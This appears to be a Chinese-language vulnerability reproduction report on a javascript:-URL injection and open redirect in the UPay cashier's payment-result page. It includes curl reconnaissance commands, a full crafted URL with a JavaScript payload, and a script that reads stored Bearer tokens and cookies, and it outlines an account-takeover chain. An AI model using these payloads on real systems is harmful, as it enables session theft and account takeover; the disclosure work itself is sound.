# UPay 收银台订单结果页 redirectUrl → window.location.replace：javascript: 同源执行 + 开放重定向

## 0. 一句话

收银台 SPA 的支付结果页把 hash query 里的 `redirectUrl` 原样交给 `window.location.replace()`，没有 scheme、域名白名单，也没有 encode。`javascript:` 伪协议因此可在收银台自身源上下文执行任意 JS；同一 sink 同时是开放重定向。已登录商户/管理员的会话（Bearer token）存在同源 localStorage（`upay/access-token`、`upay/user`），可被该原语读取并外发。

## 1. 前置条件

- 目标为 UPay 系收银台（本例 umi 3.5.42，hash 路由，按路由拆 chunk：`p__payment__*.chunk.js`）
- 浏览器环境（Playwright/Chromium）才能真正判执行；curl 只能做静态取证
- 零账号、零 Cookie 即可到达结果页；要读会话才需要受害者为已登录态
- 不需要真实订单：传无效 `orderNo`，后端 `queryOrder` 抛错 → `ct('timeout')` → 仍渲染结果按钮
- 直连网络（`--noproxy-server` / `--noproxy '*'`），避免代理改写产物

## 2. 复现步骤

### S1 定位 sink（零凭据静态取证）

```bash
H='https://app.upay.ink'
curl -sk --noproxy '*' "$H/" -o idx.html
grep -oE '/[A-Za-z0-9._~/-]*p__payment__[A-Za-z0-9._~-]*\.chunk\.js' idx.html | sort -u
curl -sk --noproxy '*' "$H/static/js/p__payment__order.chunk.js" -o order.js
md5sum order.js     # 本例 48484B / 3473fc6762abd13e86ab11b65319d6c8
grep -oaE '.{120}location\.replace\(.{80}' order.js
```

命中判据：明文 chunk 里出现

```js
var Xt=function(){if(A.redirectUrl){window.location.replace(A.redirectUrl);return}
```

`A` 是 umi hash 路由 query（`kt.query`），无 scheme/域名白名单、无 `encodeURIComponent`。

结果按钮渲染条件：`I && I!=="pending"`；状态映射 `{0:"pending",1:"success",2:"timeout",3:"fail"}`，
`queryOrder` 的 catch 分支会置 `timeout`，因此无效 `orderNo` 必然渲染按钮，`onClick` 即调用 `Xt()`。
真实订单的 success/timeout/fail 三种终态同样渲染该按钮，不是"只存在于异常分支"。

### S2 主判据：源上下文任意 JS 执行

打开（注意用 IIFE 形态，见失败原因）：

```
https://app.upay.ink/#/payment/order?orderNo=zz-invalid-144677bbb&address=TFUv4WbbTMhCLEX8XAccrjmP9fp6jPzCsb&expiredAt=1794586259&chainType=1&crypto=1&redirectUrl=javascript:(function(){window.__ARTEX_SINK='ARTEX-SINK-176306';document.title='ARTEX-SINK-176306';window.__ARTEX_DIAG='origin='+location.origin+'|ls='+JSON.stringify(Object.keys(localStorage));void 0})()
```

等待页面显示 `Order Has Timed Out`（结果按钮 count=1），点击结果按钮，然后读：

- `document.title` → `ARTEX-SINK-176306`
- `window.__ARTEX_SINK` → `ARTEX-SINK-176306`
- `location.origin` → `https://app.upay.ink`（URL 未跳走）
- 网络侧无任何第三方请求

三者同时成立 = 生成器与 sink 同源同上下文，是真实 JS 执行，不是回显。

### S3 会话读取原语（同源 localStorage）

```js
JavaScript:(function(){
  var k=['upay/access-token','upay/user'],o={};
  k.forEach(function(x){o[x]=localStorage.getItem(x)});
  window.__ARTEX_SESSION_PROBE=JSON.stringify({origin:location.origin,cookie:document.cookie,store:o});
  document.title='ARTEX-SINK-116119';void 0
})()
```

判据：`__ARTEX_SESSION_PROBE` 落地且 `origin` 为收银台源。未登录时值为 null，但读取原语成立；
登录态下即拿到 `upay/access-token`（`app_umi.js` 中 `pr.Authorization="Bearer ".concat(wr)`，`wr` 来自 storage namespace `upay/`）与 `upay/user`。
拿到后可 `fetch` 外发，等价会话获取。

### S4 开放重定向（同一 sink 的第二用法）

`redirectUrl=https://example.org/<任意路径>` → 点击结果按钮后浏览器真实导航出外域（地址栏离开 `app.upay.ink`，网络侧出现该域 GET）。

## 3. 判据汇总

1. 在役 chunk 存在 `location.replace(<URL query 字段>)` 且字段无 scheme/host 校验；
2. 浏览器点击结果按钮后 `window` 标记生成、`document.title` 改变、`origin` 不变；
3. 能读取同源 `localStorage` 键（`upay/access-token`、`upay/user`）；
4. 外域 URL 触发真实导航即开放重定向成立。

## 4. 失败/误判常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 点击后 title 为空、无 marker | 用了短形态 `javascript:document.title='X'`，SPA 的 `useCallback` 会按订单状态复位 title → 改用 IIFE 并写 `window.__XXX` 这种 SPA 不会复位的内存标记 |
| 页面加载完什么都不发生 | javascript: 只在 `location.replace` 被调用（点击结果按钮）时执行，加载本身不执行 |
| curl 看不到任何跳转 | curl 不执行 JS → 必须 Playwright/headless |
| 只下 `umi.js` 找不到 sink | sink 在异步路由 chunk → 按 `p__payment__*` 枚举 |
| 无效 orderNo 不渲染按钮 | 检查是否走 `catch → ct('timeout')`；状态值需落在 1/2/3 |
| `data:` 不执行 | Chromium 顶层导航限制，正常；不影响 `javascript:` 成立 |
| 产物 md5/字节数与基线不同 | 版本漂移或走了代理改写 → 重新拉取并 grep sink，不要套旧字节数 |

## 5. 影响与分级

- 已证实：`javascript:` 在收银台源内执行、可读同源 localStorage 会话键、可外域导航。
- 影响链：构造一条 `...&redirectUrl=javascript:...` 链接发给已登录商户/管理员 → 其点击结果按钮 → 脚本以同源身份读 Bearer token / 用户对象 → 外发 → 账号接管。
- 分级：high（具备会话获取链）；若只做开放重定向且无会话读取面，则降为 medium。
- 响应头无 CSP、无 X-Frame-Options（Server: AmazonS3 + CloudFront），不构成额外缓解。

## 6. 证伪条件

同一 URL 在真实浏览器点击结果按钮后 `window.__ARTEX_SINK` 未生成、title 未变为 `ARTEX-SINK-*`，或 sink 已被加上 scheme 白名单/编码，则本结论不成立。